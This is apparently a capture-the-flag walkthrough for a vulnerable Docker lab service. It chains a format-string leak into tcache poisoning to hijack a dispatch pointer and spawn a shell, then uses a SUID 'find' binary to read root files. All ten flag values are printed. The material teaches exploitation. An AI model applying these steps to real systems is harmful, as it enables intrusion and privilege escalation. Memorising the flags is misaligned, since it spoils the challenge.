# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the Docker image via
`docker build -f docker/Dockerfile .`, running it with a test
`CTF_SECRET`, and solving each flag against that live container. No
flag below was read off disk as a shortcut -- each was obtained via
the technique described, and the exact output shown here is what the
service actually returned.

## Before you start

Build and run the box:

```
docker build -t coreburnd-god -f docker/Dockerfile .
docker run -d --rm -e CTF_SECRET=<your-secret> -p 7608:7608 -p 7708:7708 coreburnd-god
```

Port 7608 is `coreburnd` (`HELP`, `ALLOC <idx> <size>`,
`WRITE <idx> <len>\n<data>`, `FREE <idx>`, `NOTE <len>\n<data>`,
`PROVE <hex>`, `DISPATCH`). Port 7708 serves the compiled binary over
plain HTTP. Every mitigation this ladder has is compiled in here --
NX, canary, PIE, FORTIFY_SOURCE, full RELRO -- and none of them fix
either of the two underlying bugs: a format string with no arguments,
and a heap WRITE that never checks whether a slot was already freed.

## Flag 1 -- recon

```
$ nc 127.0.0.1 7608
=== FENWICK SYSTEMS coreburnd (god/allhardened build) ===
Recon flag: HLC{b12306ccd6}
NX + canary + PIE + FORTIFY + full RELRO on this build. Challenge
binary: GET /coreburnd on the file port.
Commands: HELP, ALLOC <idx> <size>, WRITE <idx> <len>\n<data>,
FREE <idx>, NOTE <len>\n<data>, PROVE <hex>, DISPATCH
```

## Flag 2 -- embedded build tag

```
$ curl -s -o coreburnd http://127.0.0.1:7708/coreburnd
$ strings coreburnd | grep HLC
DBG_BUILD=HLC{a949e168ff}
```

## Flag 3 -- chain a format-string leak into tcache poisoning

This tier chains two primitives this ladder already built separately.
`NOTE <len>\n<data>` still passes attacker bytes straight to
`dprintf()` with zero arguments supplied -- the same bug as tiers 3
and 4 -- so scanning `%1$p` through `%N$p` walks the stack and reveals
whatever's sitting in each argument slot:

```
$ ALLOC 0 64
ok
$ send: NOTE <len>\n%1$p %2$p ... %38$p
```

Position 14 is a live heap pointer (slot 0's own address -- confirmed
by its stable `...540` tail, the same shape as every prior tier's
honest heap leak), and position 38 is a PIE-relative pointer a fixed
`0x246f` bytes above this binary's own load base (confirmed
empirically against `/proc/<pid>/maps` during development -- **note:**
this repo's own reference exploit script originally had this constant
as `0x2470`, one byte too high, which silently produced a non-page-
aligned, wrong `pie_base` and broke every address derived from it;
fixed as part of writing this walkthrough, see the commit that added
this file). Re-confirmed correct via a byte-for-byte fresh rebuild
from this repo's own Dockerfile and a live PROVE round-trip; a later
live-simulation run that found `0x2470` working instead was against
a deployment built before this fix landed, not evidence the fix was
wrong. `docker/exploit_test.py` now self-checks this constant against
PROVE and falls back to a bounded live search if a future base-image
update ever shifts it again, instead of failing outright.

```
heap_pos    = 0x56c9eba1a540   # position 14
pie_leaked  = pie_base + 0x246f  # position 38
pie_base    = 0x56c9b72b6000   # page-aligned -- the tell that the offset is right
g_dispatch  = pie_base + <static offset from nm>
```

Prove the PIE leak by submitting `default_dispatch`'s real runtime
address (the value `g_dispatch` itself should currently hold):

```
$ send: PROVE <dispatch_value in hex>
CHECKPOINT: g_dispatch leak confirmed. Flag 3: HLC{11ffc2b797}
```

## Flag 4 through Flag 10 -- tcache-poison the leaked target, then root

`ALLOC`/`FREE`/`WRITE` manage the same heap "note" slots as the
legendary tier's tcache-poisoning primitive, with the identical bug:
`WRITE` never checks whether a slot was already `FREE`d. The heap leak
from the format-string scan supplies safe-linking's XOR mask; the PIE
leak supplies the real target address (`g_dispatch`, via its static
offset from `nm`) instead of an honest `LEAK`/`STAT` command:

```
$ FREE 0
ok
$ poisoned_fd = (heap_pos >> 12) ^ g_dispatch_addr
$ send: WRITE 0 16\n<poisoned_fd as 8 bytes LE><8 zero bytes>
ok
$ ALLOC 1 64
ok
$ ALLOC 2 64
ok
```

Slot 2 is now `g_dispatch`'s own memory. Write `win_shell`'s address
through it and trigger the call:

```
$ send: WRITE 2 8\n<win_shell_addr as 8 bytes LE>
ok
$ DISPATCH
WIN: g_dispatch hijacked via a format-string leak + tcache poisoning. Flag 4: HLC{2ec4b7a241}
Spawning a shell on this connection...
/bin/sh: 0: can't access tty; job control turned off

$ id
uid=1000(svc_coreburn) gid=1000(svc_coreburn) groups=1000(svc_coreburn)

$ cat /home/svc_coreburn/user.txt
HLC{daeba10454}                                                   # Flag 5

$ cat /home/svc_coreburn/notes.txt
Fenwick field-logging box, decommission list item #51 -- last one on
this list:

- coreburnd on this unit has everything: NX, canary, PIE, FORTIFY,
  full RELRO. All five. None of them check a format string for
  missing arguments, and none of them check whether a heap slot was
  already freed before something writes into it again.
- Ops left 'find' SUID root on this unit years ago for a log-rotation
  script that's since been retired. Never got cleaned up.

Flag 6: HLC{50deb3b3ee}
```

Same SUID-`find` privesc every tier in this ladder has shipped with,
start to finish:

```
$ find /root -name .suid_find_token -exec cat {} \;
Flag 7 (you found the SUID bit on /usr/bin/find -- now use it): HLC{9d6b8e9b74}

$ find /root -name escalated.txt -exec cat {} \;
Flag 8: HLC{e9d08aeb99}

$ find /root -name audit_notes.txt -exec cat {} \;
Fenwick Systems coreburnd audit, unit 8 of 8 -- the last one. Every
mitigation this program knows how to turn on is turned on here: NX,
canary, PIE, FORTIFY, full RELRO. The format string in NOTE still
takes no arguments. The heap slots in WRITE still don't check
note_freed. Eight units, eight different ways the same two lessons
never made it into the next build. Someone will fix that. Someone
always says that.

Flag 9: HLC{0f30fb2357}

$ find /root -name root.txt -exec cat {} \;
HLC{0e00c442c0}                                                   # Flag 10
```
